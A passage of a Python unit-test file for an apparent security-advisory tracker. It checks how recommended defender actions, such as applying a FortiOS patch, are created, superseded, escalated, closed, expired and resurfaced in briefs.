        rows = {row["action_id"]: row for row in self._rows()}
        self.assertEqual(rows[already]["urgency"], "now")
        self.assertEqual(rows[standing]["urgency"], "watch")

    def test_applying_nothing_still_escalates_what_is_standing(self):
        event_id = self._grounded_event()
        standing = self._apply(event_id, _proposal())[0]

        self._apply(event_id, facts={"exploitation_status": "exploited_in_wild"})

        self.assertEqual(self._rows(event_id)[0]["urgency"], "now")
        self.assertEqual(self._rows(event_id)[0]["action_id"], standing)

    def test_a_reuse_of_a_closed_action_leaves_it_closed_and_creates_nothing(self):
        event_id = self._grounded_event()
        self._apply(event_id, _proposal())
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        action_ids = self._apply(event_id, _proposal(disposition="REUSE"))

        self.assertEqual(action_ids, [])
        rows = self._rows(event_id)
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["state"], "completed")

    def test_a_supersede_replaces_the_action_it_names(self):
        event_id = self._grounded_event()
        first = self._apply(event_id, _proposal(text="Monitor for a FortiOS patch"))[0]

        second = self._apply(
            event_id,
            _proposal(
                disposition="SUPERSEDE",
                supersedes=first,
                text="Apply FortiOS 7.4.7 or later",
            ),
        )[0]

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[first]["state"], "superseded")
        self.assertEqual(rows[first]["superseded_by"], second)
        self.assertEqual(rows[first]["closed_at"], NOW.isoformat())
        self.assertEqual(rows[first]["close_reason"], "superseded")
        self.assertEqual(rows[second]["state"], "open")

    def _two_standing(self, event_id):
        monitor = self._apply(
            event_id,
            _proposal(
                action_class="monitor", text="Monitor Fortinet advisories for a patch"
            ),
        )[0]
        patch = self._apply(event_id, _proposal(text="Apply FortiOS 7.4.7 or later"))[0]

        return monitor, patch

    def test_a_supersede_landing_on_a_standing_action_still_replaces(self):
        event_id = self._grounded_event()
        monitor, patch = self._two_standing(event_id)

        landed = self._apply(
            event_id,
            _proposal(
                disposition="SUPERSEDE",
                supersedes=monitor,
                text="Apply FortiOS 7.4.7 or later",
            ),
        )

        self.assertEqual(landed, [patch])
        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[monitor]["state"], "superseded")
        self.assertEqual(rows[monitor]["superseded_by"], patch)
        self.assertEqual(rows[monitor]["close_reason"], "superseded")

    def test_a_reworded_supersede_that_collides_still_replaces(self):
        event_id = self._grounded_event()
        monitor, patch = self._two_standing(event_id)

        self._apply(
            event_id,
            _proposal(
                disposition="SUPERSEDE",
                supersedes=monitor,
                text="Deploy FortiOS 7.4.7 or later",
            ),
        )

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[monitor]["state"], "superseded")
        self.assertEqual(rows[monitor]["superseded_by"], patch)

    def test_a_supersede_counted_after_a_collision_is_reported_by_gate_two(self):
        event_id = self._grounded_event()
        monitor, patch = self._two_standing(event_id)
        before = actions.snapshot(self.con)

        self._apply(
            event_id,
            _proposal(
                disposition="SUPERSEDE",
                supersedes=monitor,
                text="Apply FortiOS 7.4.7 or later",
            ),
        )

        changes = emission.action_delta(before, actions.snapshot(self.con), NOW)
        self.assertEqual(
            [(change.action_id, change.kind) for change in changes],
            [(monitor, "superseded")],
        )

    def test_a_supersede_colliding_with_a_closed_action_replaces_nothing(self):
        event_id = self._grounded_event()
        monitor, patch = self._two_standing(event_id)
        self.con.execute(
            "UPDATE actions SET state = 'completed' WHERE action_id = ?", (patch,)
        )
        self.con.commit()

        landed = self._apply(
            event_id,
            _proposal(
                disposition="SUPERSEDE",
                supersedes=monitor,
                text="Apply FortiOS 7.4.7 or later",
            ),
        )

        self.assertEqual(landed, [])
        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[monitor]["state"], "open")
        self.assertIsNone(rows[monitor]["superseded_by"])

    def test_an_action_may_not_supersede_itself(self):
        event_id = self._grounded_event()
        standing = self._apply(event_id, _proposal())[0]

        self._apply(event_id, _proposal(disposition="SUPERSEDE", supersedes=standing))

        row = self._rows(event_id)[0]
        self.assertEqual(row["state"], "open")
        self.assertIsNone(row["superseded_by"])

    def test_a_disposition_the_model_miscased_is_still_a_supersession(self):
        event_id = self._grounded_event()
        monitor, patch = self._two_standing(event_id)

        self._apply(
            event_id,
            _proposal(
                disposition="  supersede ",
                supersedes=monitor,
                text="Apply FortiOS 7.4.7 or later",
            ),
        )

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[monitor]["state"], "superseded")
        self.assertEqual(rows[monitor]["superseded_by"], patch)

    def test_an_addition_naming_a_predecessor_supersedes_nothing(self):
        event_id = self._grounded_event()
        standing = self._apply(event_id, _proposal(text="Monitor for a FortiOS patch"))[
            0
        ]

        self._apply(
            event_id,
            _proposal(disposition="ADD", supersedes=standing),
        )

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[standing]["state"], "open")
        self.assertIsNone(rows[standing]["superseded_by"])
        self.assertEqual(len(rows), 2)

    def test_a_reuse_naming_a_predecessor_supersedes_nothing(self):
        event_id = self._grounded_event()
        standing = self._apply(event_id, _proposal(text="Monitor for a FortiOS patch"))[
            0
        ]

        self._apply(
            event_id,
            _proposal(disposition="REUSE", supersedes=standing),
        )

        self.assertEqual(self._rows(event_id)[0]["state"], "open")

    def test_a_supersede_naming_nothing_is_treated_as_an_addition(self):
        event_id = self._grounded_event()

        action_ids = self._apply(
            event_id, _proposal(disposition="SUPERSEDE", supersedes=None)
        )

        self.assertEqual(len(action_ids), 1)
        self.assertEqual(self._rows(event_id)[0]["state"], "open")

    def test_a_supersede_naming_an_unknown_action_is_treated_as_an_addition(self):
        event_id = self._grounded_event()

        action_ids = self._apply(
            event_id, _proposal(disposition="SUPERSEDE", supersedes=987)
        )

        self.assertEqual(len(action_ids), 1)
        self.assertEqual(self._rows(event_id)[0]["state"], "open")

    def test_a_supersede_may_not_reach_another_events_action(self):
        other = self._grounded_event(article_id="a9")
        theirs = self._apply(other, _proposal(text="Monitor for a FortiOS patch"))[0]
        event_id = self._grounded_event(article_id="a8")

        self._apply(event_id, _proposal(disposition="SUPERSEDE", supersedes=theirs))

        self.assertEqual(self._rows(other)[0]["state"], "open")

    def test_a_supersede_of_a_closed_action_leaves_it_closed(self):
        event_id = self._grounded_event()
        first = self._apply(event_id, _proposal(text="Monitor for a FortiOS patch"))[0]
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        self._apply(event_id, _proposal(disposition="SUPERSEDE", supersedes=first))

        rows = {row["action_id"]: row for row in self._rows(event_id)}
        self.assertEqual(rows[first]["state"], "completed")
        self.assertIsNone(rows[first]["superseded_by"])

    def test_an_action_lands_on_the_surviving_event_after_a_merge(self):
        survivor = self._grounded_event()
        absorbed = self._grounded_event(article_id="a2")
        self._merge(absorbed, survivor)

        self._apply(absorbed, _proposal())

        self.assertEqual(len(self._rows(survivor)), 1)
        self.assertEqual(self._rows(absorbed), [])

    def test_an_absorbed_events_action_is_reused_not_duplicated(self):
        survivor = self._grounded_event()
        absorbed = self._grounded_event(article_id="a2")
        first = self._apply(absorbed, _proposal())[0]
        self._merge(absorbed, survivor)

        second = self._apply(survivor, _proposal())

        self.assertEqual(second, [first])
        self.assertEqual(len(self.con.execute("SELECT * FROM actions").fetchall()), 1)

    def test_an_unknown_disposition_is_treated_as_an_addition(self):
        event_id = self._grounded_event()

        action_ids = self._apply(event_id, _proposal(disposition="MAYBE"))

        self.assertEqual(len(action_ids), 1)


class TestOpenActions(_ActionsTest):

    def _prepared(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))
        self._entry(event_id)

        return event_id

    def _open(self, event_id, **overrides):
        return actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal(**overrides)],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW,
        )[0]

    def test_an_open_action_reads_back_as_an_action_state(self):
        event_id = self._prepared()
        action_id = self._open(event_id)

        state = actions.open_actions(self.con)[0]

        self.assertIsInstance(state, emission.ActionState)
        self.assertEqual(state.action_id, action_id)
        self.assertEqual(state.fingerprint, fingerprint.fingerprint(_proposal().text))
        self.assertEqual(state.urgency, "watch")
        self.assertEqual(state.state, "open")
        self.assertEqual(state.created_at, NOW)
        self.assertIsNone(state.last_emitted_at)
        self.assertEqual(state.emit_count, 0)
        self.assertIsNone(state.next_surface_at)
        self.assertIsNone(state.superseded_by)

    def test_a_closed_action_is_not_open(self):
        event_id = self._prepared()
        self._open(event_id)
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        self.assertEqual(actions.open_actions(self.con), [])

    def test_a_snoozed_action_is_still_open(self):
        event_id = self._prepared()
        action_id = self._open(event_id)
        self.con.execute("UPDATE actions SET state = 'snoozed'")
        self.con.commit()

        self.assertEqual(
            [s.action_id for s in actions.open_actions(self.con)], [action_id]
        )

    def test_open_actions_can_be_asked_about_one_event(self):
        first = self._prepared()
        mine = self._open(first)
        second = self._event(article_id="a2")
        self._link(second, self._entity("Ivanti"))
        actions.apply(
            self.con,
            event_id=second,
            proposals=[_proposal(condition="If you run Ivanti Connect Secure")],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW,
        )

        states = actions.open_actions(self.con, event_id=first)

        self.assertEqual([state.action_id for state in states], [mine])

    def test_an_absorbed_events_actions_are_the_survivors(self):
        survivor = self._prepared()
        absorbed = self._event(article_id="a2")
        self._link(absorbed, self._entity("Ivanti"))
        theirs = self._open(absorbed, condition="If you run Ivanti Connect Secure")
        self._merge(absorbed, survivor)

        states = actions.open_actions(self.con, event_id=survivor)

        self.assertIn(theirs, [state.action_id for state in states])

    def test_the_snapshot_carries_every_action_whatever_its_state(self):
        event_id = self._prepared()
        action_id = self._open(event_id)
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        snapshot = actions.snapshot(self.con)

        self.assertEqual([state.action_id for state in snapshot], [action_id])
        self.assertEqual(snapshot[0].state, "completed")

    def test_the_snapshot_of_an_empty_database_is_empty(self):
        self.assertEqual(actions.snapshot(self.con), [])

    def test_a_naive_timestamp_reads_back_as_utc(self):
        event_id = self._prepared()
        self._open(event_id)
        self.con.execute("UPDATE actions SET created_at = '2026-09-07T12:00:00'")
        self.con.commit()

        self.assertEqual(actions.snapshot(self.con)[0].created_at, NOW)

    def test_a_naive_now_is_stored_as_utc(self):
        event_id = self._prepared()
        actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal(text="Rotate the SSL-VPN credentials")],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW.replace(tzinfo=None),
        )

        stored = self.con.execute(
            "SELECT created_at FROM actions ORDER BY action_id DESC LIMIT 1"
        ).fetchone()[0]
        self.assertEqual(stored, NOW.isoformat())

    def test_a_caller_that_is_naive_throughout_reaches_gate_two_intact(self):
        naive = NOW.replace(tzinfo=None)
        event_id = self._prepared()
        action_ids = actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal()],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=naive,
        )
        actions.touch_emitted(self.con, action_ids, naive)

        changes = emission.action_delta(
            actions.snapshot(self.con), actions.snapshot(self.con), naive
        )

        self.assertEqual(changes, [])


class TestClosure(_ActionsTest):

    def _prepared(self, **overrides):
        event_id = self._event(**overrides)
        self._link(event_id, self._entity("Fortinet"))
        self._entry(event_id, article_id=overrides.get("article_id", "a1"))

        return event_id

    def _open(self, event_id, **overrides):
        return actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal(**overrides)],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW,
        )[0]

    def _state(self, action_id):
        return self.con.execute(
            "SELECT * FROM actions WHERE action_id = ?", (action_id,)
        ).fetchone()

    def test_a_resolved_event_completes_its_open_actions(self):
        event_id = self._prepared()
        action_id = self._open(event_id)

        closed = actions.close_for_event(
            self.con, event_id=event_id, state="resolved", now=LATER
        )

        row = self._state(action_id)
        self.assertEqual(closed, 1)
        self.assertEqual(row["state"], "completed")
        self.assertEqual(row["closed_at"], LATER.isoformat())
        self.assertEqual(row["close_reason"], "event_resolved")

    def test_a_retracted_event_completes_its_open_actions(self):
        event_id = self._prepared()
        action_id = self._open(event_id)

        actions.close_for_event(
            self.con, event_id=event_id, state="retracted", now=LATER
        )

        self.assertEqual(self._state(action_id)["state"], "completed")
        self.assertEqual(self._state(action_id)["close_reason"], "event_retracted")

    def test_a_mitigated_event_completes_only_its_monitoring(self):
        event_id = self._prepared()
        watching = self._open(
            event_id, action_class="monitor", text="Monitor for a patch"
        )
        patching = self._open(event_id, action_class="patch")

        closed = actions.close_for_event(
            self.con, event_id=event_id, state="mitigated", now=LATER
        )

        self.assertEqual(closed, 1)
        self.assertEqual(self._state(watching)["state"], "completed")
        self.assertEqual(self._state(watching)["close_reason"], "event_mitigated")
        self.assertEqual(self._state(patching)["state"], "open")

    def test_a_state_that_closes_nothing_closes_nothing(self):
        event_id = self._prepared()
        action_id = self._open(event_id)

        for state in ("emerging", "developing", "confirmed", "disputed", "dormant"):
            with self.subTest(state=state):
                closed = actions.close_for_event(
                    self.con, event_id=event_id, state=state, now=LATER
                )

                self.assertEqual(closed, 0)
                self.assertEqual(self._state(action_id)["state"], "open")

    def test_a_snoozed_action_is_closed_with_the_open_ones(self):
        event_id = self._prepared()
        action_id = self._open(event_id)
        self.con.execute("UPDATE actions SET state = 'snoozed'")
        self.con.commit()

        actions.close_for_event(
            self.con, event_id=event_id, state="resolved", now=LATER
        )

        self.assertEqual(self._state(action_id)["state"], "completed")

    def test_an_already_closed_action_is_not_closed_again(self):
        event_id = self._prepared()
        action_id = self._open(event_id)
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        closed = actions.close_for_event(
            self.con, event_id=event_id, state="resolved", now=LATER
        )

        self.assertEqual(closed, 0)
        self.assertEqual(self._state(action_id)["closed_at"], NOW.isoformat())

    def test_another_events_actions_are_left_alone(self):
        mine = self._prepared()
        action_id = self._open(mine)
        theirs = self._prepared(article_id="a2")

        actions.close_for_event(self.con, event_id=theirs, state="resolved", now=LATER)

        self.assertEqual(self._state(action_id)["state"], "open")

    def test_an_absorbed_events_actions_close_with_the_survivor(self):
        survivor = self._prepared()
        absorbed = self._prepared(article_id="a2")
        action_id = self._open(absorbed)
        self._merge(absorbed, survivor)

        closed = actions.close_for_event(
            self.con, event_id=survivor, state="resolved", now=LATER
        )

        self.assertEqual(closed, 1)
        self.assertEqual(self._state(action_id)["state"], "completed")


class TestExpiry(_ActionsTest):

    def _prepared(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))
        self._entry(event_id)

        return event_id

    def _open(self, event_id, **overrides):
        return actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal(**overrides)],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW,
        )[0]

    def test_an_action_past_its_expiry_is_expired(self):
        event_id = self._prepared()
        action_id = self._open(event_id)

        expired = actions.expire(self.con, NOW + timedelta(days=15))

        row = self.con.execute(
            "SELECT * FROM actions WHERE action_id = ?", (action_id,)
        ).fetchone()
        self.assertEqual(len(expired), 1)
        self.assertEqual(row["state"], "expired")
        self.assertEqual(row["close_reason"], "expired_unheard")

    def test_the_expiry_reports_what_went_unheard(self):
        event_id = self._prepared()
        action_id = self._open(event_id)

        expired = actions.expire(self.con, NOW + timedelta(days=15))

        self.assertEqual(expired[0]["action_id"], action_id)
        self.assertEqual(expired[0]["action_class"], "patch")
        self.assertEqual(expired[0]["text"], "Apply FortiOS 7.4.7 or later")
        self.assertEqual(expired[0]["event_id"], event_id)
        self.assertEqual(expired[0]["state"], "expired")

    def test_an_expiry_stays_unreported_until_a_brief_carries_it(self):
        """The expiry has to outlive the run that made it: on the four-hourly cron
        five runs in six send no brief, and `expire` reports only what it expired."""
        event_id = self._prepared()
        action_id = self._open(event_id)
        later = NOW + timedelta(days=15)
        actions.expire(self.con, later)

        owed = actions.unreported_expiries(self.con)

        self.assertEqual([row["action_id"] for row in owed], [action_id])
        self.assertEqual(owed[0]["close_reason"], "expired_unheard")

    def test_an_expiry_a_brief_has_carried_is_not_owed_again(self):
        event_id = self._prepared()
        action_id = self._open(event_id)
        later = NOW + timedelta(days=15)
        actions.expire(self.con, later)

        actions.touch_emitted(self.con, [action_id], later + timedelta(hours=1))

        self.assertEqual(actions.unreported_expiries(self.con), [])

    def test_a_closure_that_is_not_an_expiry_is_never_owed_as_one(self):
        event_id = self._prepared()
        self._open(event_id)
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        self.assertEqual(actions.unreported_expiries(self.con), [])

    def test_an_expiry_of_an_action_a_brief_carried_while_it_was_open_is_still_owed(
        self,
    ):
        event_id = self._prepared()
        action_id = self._open(event_id)
        actions.touch_emitted(self.con, [action_id], NOW)

        actions.expire(self.con, NOW + timedelta(days=15))

        self.assertEqual(
            [row["action_id"] for row in actions.unreported_expiries(self.con)],
            [action_id],
        )

    def test_an_action_on_its_expiry_date_is_not_yet_expired(self):
        event_id = self._prepared()
        self._open(event_id)

        self.assertEqual(actions.expire(self.con, NOW + timedelta(days=14)), [])

    def test_an_action_a_moment_past_its_expiry_is_expired(self):
        event_id = self._prepared()
        self._open(event_id)

        expired = actions.expire(self.con, NOW + timedelta(days=14, microseconds=1))

        self.assertEqual(len(expired), 1)

    def test_a_closed_action_is_never_expired(self):
        event_id = self._prepared()
        self._open(event_id)
        actions.close_for_event(self.con, event_id=event_id, state="resolved", now=NOW)

        self.assertEqual(actions.expire(self.con, NOW + timedelta(days=90)), [])

    def test_a_snoozed_action_expires_like_an_open_one(self):
        event_id = self._prepared()
        self._open(event_id)
        self.con.execute("UPDATE actions SET state = 'snoozed'")
        self.con.commit()

        expired = actions.expire(self.con, NOW + timedelta(days=90))

        self.assertEqual([row["state"] for row in expired], ["expired"])

    def test_a_snoozed_action_inside_its_window_is_left_alone(self):
        event_id = self._prepared()
        action_id = self._open(event_id)
        self.con.execute("UPDATE actions SET state = 'snoozed'")
        self.con.commit()

        self.assertEqual(actions.expire(self.con, NOW), [])
        row = self.con.execute(
            "SELECT state FROM actions WHERE action_id = ?", (action_id,)
        ).fetchone()
        self.assertEqual(row["state"], "snoozed")

    def test_expiring_twice_expires_nothing_the_second_time(self):
        event_id = self._prepared()
        self._open(event_id)
        actions.expire(self.con, NOW + timedelta(days=15))

        self.assertEqual(actions.expire(self.con, NOW + timedelta(days=16)), [])


class TestTouchEmitted(_ActionsTest):

    def _prepared(self):
        event_id = self._event()
        self._link(event_id, self._entity("Fortinet"))
        self._entry(event_id)

        return actions.apply(
            self.con,
            event_id=event_id,
            proposals=[_proposal()],
            facts={},
            severity="high",
            run_id=self.run_id,
            now=NOW,
        )[0]

    def _row(self, action_id):
        return self.con.execute(
            "SELECT * FROM actions WHERE action_id = ?", (action_id,)
        ).fetchone()

    def test_the_first_emission_stamps_both_timestamps_and_the_ladder(self):
        action_id = self._prepared()

        actions.touch_emitted(self.con, [action_id], LATER)

        row = self._row(action_id)
        self.assertEqual(row["emit_count"], 1)
        self.assertEqual(row["first_emitted_at"], LATER.isoformat())
        self.assertEqual(row["last_emitted_at"], LATER.isoformat())
        self.assertEqual(
            row["next_surface_at"],
            (LATER + timedelta(days=3)).isoformat(),
            "three days from the emission, never a rung already behind it",
        )

    def test_a_later_emission_leaves_the_first_stamp_alone(self):
        action_id = self._prepared()
        actions.touch_emitted(self.con, [action_id], LATER)

        actions.touch_emitted(self.con, [action_id], LATER + timedelta(days=3))

        row = self._row(action_id)
        self.assertEqual(row["emit_count"], 2)
        self.assertEqual(row["first_emitted_at"], LATER.isoformat())
        self.assertEqual(
            row["last_emitted_at"], (LATER + timedelta(days=3)).isoformat()
        )
        self.assertEqual(
            row["next_surface_at"], (LATER + timedelta(days=10)).isoformat()
        )

    def test_the_ladder_widens_to_a_week_after_the_third_emission(self):
        action_id = self._prepared()
        actions.touch_emitted(self.con, [action_id], LATER)
        actions.touch_emitted(self.con, [action_id], LATER + timedelta(days=3))

        actions.touch_emitted(self.con, [action_id], LATER + timedelta(days=7))

        self.assertEqual(
            self._row(action_id)["next_surface_at"],
            (LATER + timedelta(days=14)).isoformat(),
        )

    def test_a_closed_action_leaves_the_ladder_empty(self):
        action_id = self._prepared()
        self.con.execute("UPDATE actions SET state = 'completed'")
        self.con.commit()

        actions.touch_emitted(self.con, [action_id], LATER)

        self.assertIsNone(self._row(action_id)["next_surface_at"])

    def test_one_emission_of_a_repeated_id_counts_once(self):
        action_id = self._prepared()

        actions.touch_emitted(self.con, [action_id, action_id], LATER)

        row = self._row(action_id)
        self.assertEqual(row["emit_count"], 1)
        self.assertEqual(
            row["next_surface_at"], (LATER + timedelta(days=3)).isoformat()
        )

    def test_the_write_survives_a_rollback(self):
        action_id = self._prepared()

        actions.touch_emitted(self.con, [action_id], LATER)
        self.con.rollback()

        row = self._row(action_id)
        self.assertEqual(row["emit_count"], 1)
        self.assertEqual(row["last_emitted_at"], LATER.isoformat())
        self.assertIsNotNone(row["next_surface_at"])

    def test_touching_nothing_writes_nothing(self):
        action_id = self._prepared()

        actions.touch_emitted(self.con, [], LATER)

        self.assertEqual(self._row(action_id)["emit_count"], 0)

    def test_an_unknown_action_is_stepped_over(self):
        actions.touch_emitted(self.con, [4242], LATER)

        self.assertEqual(
            self.con.execute("SELECT COUNT(*) FROM actions").fetchone()[0], 0
        )


class _RunTest(_ActionsTest):

    def _grounded_event(self, article_id="a1", **kwargs):
        event_id = self._event(article_id=article_id, **kwargs)
        self._link(event_id, self._entity("Fortinet"))
        self._entry(event_id, article_id=article_id)

        return event_id

    def _run(self, client, *event_ids, cfg=None, now=NOW, usage=None):
        return actions.run(
            self.con,
            client,
            changed_event_ids=list(event_ids),
            run_id=self.run_id,
            now=now,
            cfg={} if cfg is None else cfg,
            usage=usage,
        )


class TestRun(_RunTest):

    def test_a_derived_action_is_counted_and_written(self):
        event_id = self._grounded_event()
        client = _Client(actions.ActionProposals(actions=[_proposal()]))

        outcome = self._run(client, event_id)

        self.assertEqual(outcome.derived, 1)
        self.assertEqual(outcome.created, 1)
        self.assertEqual(len(self._rows(event_id)), 1)

    def test_an_event_that_can_demand_nothing_costs_no_call(self):
        event_id = self._grounded_event(kind="other")
        client = _Client()

        outcome = self._run(client, event_id)

        self.assertEqual(outcome.derived, 0)
        self.assertEqual(client.calls, [])

    def test_a_failed_call_leaves_the_batch_standing(self):
        first = self._grounded_event()
        second = self._grounded_event(article_id="a2")
        client = _Client(None, actions.ActionProposals(actions=[_proposal()]))

        outcome = self._run(client, first, second)

        self.assertEqual(outcome.derived, 1)
        self.assertEqual(outcome.created, 1)
        self.assertEqual(len(self._rows(second)), 1)

    def test_one_event_that_raises_does_not_cost_the_others(self):
        first = self._grounded_event()
        second = self._grounded_event(article_id="a2")
        client = _Client(
            ValueError("the client blew up"),
            actions.ActionProposals(actions=[_proposal()]),
        )

        outcome = self._run(client, first, second)

        self.assertEqual(outcome.failed, 1)
        self.assertEqual(outcome.derived, 1)
        self.assertEqual(len(self._rows(second)), 1)

    def test_an_event_that_raises_mid_write_leaves_no_half_built_action(self):
        first = self._grounded_event()
        second = self._grounded_event(article_id="a2")
        client = _Client(
            actions.ActionProposals(
                actions=[_proposal(disposition="SUPERSEDE", supersedes=4242)]
            ),
            actions.ActionProposals(actions=[_proposal()]),
        )

        with mock.patch.object(actions, "_replace", side_effect=ValueError("boom")):
            outcome = self._run(client, first, second)

        self.assertEqual(outcome.failed, 1)
        self.assertEqual(self._rows(first), [])
        self.assertEqual(len(self._rows(second)), 1)

    def test_an_event_named_twice_is_derived_once(self):
        event_id = self._grounded_event()
        client = _Client(actions.ActionProposals(actions=[_proposal()]))

        outcome = self._run(client, event_id, event_id)

        self.assertEqual(len(client.calls), 1)
        self.assertEqual(outcome.derived, 1)

    def test_an_absorbed_event_and_its_survivor_are_derived_once(self):
        survivor = self._grounded_event()
        absorbed = self._grounded_event(article_id="a2")
        self._merge(absorbed, survivor)
        client = _Client(actions.ActionProposals(actions=[_proposal()]))

        self._run(client, absorbed, survivor)

        self.assertEqual(len(client.calls), 1)

    def test_the_derivation_budget_caps_what_one_run_spends(self):
        first = self._grounded_event()
        second = self._grounded_event(article_id="a2")
        client = _Client(actions.ActionProposals(actions=[_proposal()]))

        self._run(client, first, second, cfg={"actions": {"derivation_budget": 1}})

        self.assertEqual(len(client.calls), 1)

    def test_the_default_budget_is_the_module_default(self):
        self.assertEqual(actions.DERIVATION_BUDGET, 20)

    def test_a_resolved_event_has_its_actions_closed_in_the_same_run(self):
        event_id = self._grounded_event()
        client = _Client(actions.ActionProposals(actions=[_proposal()]))
        self._run(client, event_id)
        self.con.execute(
            "UPDATE events SET state = 'resolved' WHERE event_id = ?", (event_id,)
        )
        self.con.commit()
        again = _Client(actions.ActionProposals(actions=[]))

        outcome = self._run(again, event_id)

        self.assertEqual(outcome.closed, 1)
        self.assertEqual(self._rows(event_id)[0]["state"], "completed")

    def test_a_resolved_event_opens_nothing_new_for_the_reader(self):
        event_id = self._grounded_event()
        self.con.execute(
            "UPDATE events SET state = 'resolved' WHERE event_id = ?", (event_id,)
        )
        self.con.commit()
        client = _Client()

        outcome = self._run(client, event_id)

        self.assertEqual(client.calls, [])
        self.assertEqual(outcome.derived, 0)
        self.assertEqual(outcome.created, 0)
        self.assertEqual(self._rows(event_id), [])

    def test_an_unknown_event_is_stepped_over_without_failing_the_run(self):
        client = _Client()

        outcome = self._run(client, 4242)

        self.assertEqual(outcome, actions.ActionRun())
        self.assertEqual(client.calls, [])

    def test_an_action_past_its_date_expires_in_the_run(self):
        event_id = self._grounded_event()
        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)

        outcome = self._run(
            _Client(actions.ActionProposals(actions=[])),
            event_id,
            now=NOW + timedelta(days=15),
        )

        self.assertEqual(outcome.expired, 1)
        self.assertEqual(self._rows(event_id)[0]["state"], "expired")

    def test_an_expiry_is_swept_even_when_no_event_changed(self):
        event_id = self._grounded_event()
        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)

        outcome = self._run(_Client(), now=NOW + timedelta(days=15))

        self.assertEqual(outcome.expired, 1)

    def test_a_supersede_is_counted(self):
        event_id = self._grounded_event()
        first = self._run(
            _Client(
                actions.ActionProposals(
                    actions=[_proposal(text="Monitor for a FortiOS patch")]
                )
            ),
            event_id,
        )
        self.assertEqual(first.created, 1)
        predecessor = self._rows(event_id)[0]["action_id"]

        outcome = self._run(
            _Client(
                actions.ActionProposals(
                    actions=[_proposal(disposition="SUPERSEDE", supersedes=predecessor)]
                )
            ),
            event_id,
        )

        self.assertEqual(outcome.superseded, 1)

    def test_a_supersede_that_replaced_nothing_is_not_counted(self):
        event_id = self._grounded_event()
        client = _Client(
            actions.ActionProposals(
                actions=[_proposal(disposition="SUPERSEDE", supersedes=987)]
            )
        )

        outcome = self._run(client, event_id)

        self.assertEqual(outcome.created, 1)
        self.assertEqual(outcome.superseded, 0)

    def test_a_failed_derivation_still_escalates_the_standing_actions(self):
        event_id = self._grounded_event()
        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)
        self._fact(event_id, "exploitation_status", "exploited_in_wild")

        outcome = self._run(_Client(None), event_id)

        self.assertEqual(outcome.derived, 0)
        self.assertEqual(self._rows(event_id)[0]["urgency"], "now")

    def test_the_run_records_its_calls_against_the_usage_tracker(self):
        event_id = self._grounded_event()
        usage = llm.UsageTracker()

        self._run(_Client(actions.ActionProposals(actions=[])), event_id, usage=usage)

        self.assertEqual(usage.total.calls, 1)

    def test_a_run_over_nothing_changes_nothing(self):
        outcome = self._run(_Client())

        self.assertEqual(outcome, actions.ActionRun())


class TestGateTwo(_RunTest):

    def test_a_created_action_is_a_change_gate_two_emits_on(self):
        event_id = self._grounded_event()
        before = actions.snapshot(self.con)

        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)

        changes = emission.action_delta(before, actions.snapshot(self.con), NOW)
        self.assertEqual([change.kind for change in changes], ["created"])
        self.assertTrue(emission.should_send(changes))

    def test_an_unchanged_action_is_not_a_change(self):
        event_id = self._grounded_event()
        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)
        before = actions.snapshot(self.con)

        self._run(
            _Client(actions.ActionProposals(actions=[_proposal(disposition="REUSE")])),
            event_id,
        )

        changes = emission.action_delta(before, actions.snapshot(self.con), NOW)
        self.assertEqual(changes, [])
        self.assertFalse(emission.should_send(changes))

    def test_exploitation_moving_escalates_the_standing_action(self):
        event_id = self._grounded_event()
        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)
        before = actions.snapshot(self.con)
        self._fact(event_id, "exploitation_status", "exploited_in_wild")

        self._run(
            _Client(actions.ActionProposals(actions=[_proposal(disposition="REUSE")])),
            event_id,
        )

        changes = emission.action_delta(before, actions.snapshot(self.con), NOW)
        self.assertEqual([change.kind for change in changes], ["escalated"])
        self.assertIn("watch -> now", changes[0].detail)

    def test_an_action_born_closed_is_never_reported_as_new(self):
        event_id = self._grounded_event()
        self.con.execute(
            "UPDATE events SET state = 'mitigated' WHERE event_id = ?", (event_id,)
        )
        self.con.commit()
        before = actions.snapshot(self.con)
        proposal = _proposal(
            action_class="monitor", text="Monitor Fortinet advisories for a patch"
        )

        outcome = self._run(
            _Client(actions.ActionProposals(actions=[proposal])), event_id
        )

        self.assertEqual(outcome.closed, 1)
        self.assertEqual(self._rows(event_id)[0]["state"], "completed")
        changes = emission.action_delta(before, actions.snapshot(self.con), NOW)
        self.assertEqual(changes, [])
        self.assertFalse(emission.should_send(changes))

    def test_a_closed_action_is_a_change_gate_two_emits_on(self):
        event_id = self._grounded_event()
        self._run(_Client(actions.ActionProposals(actions=[_proposal()])), event_id)
        before = actions.snapshot(self.con)
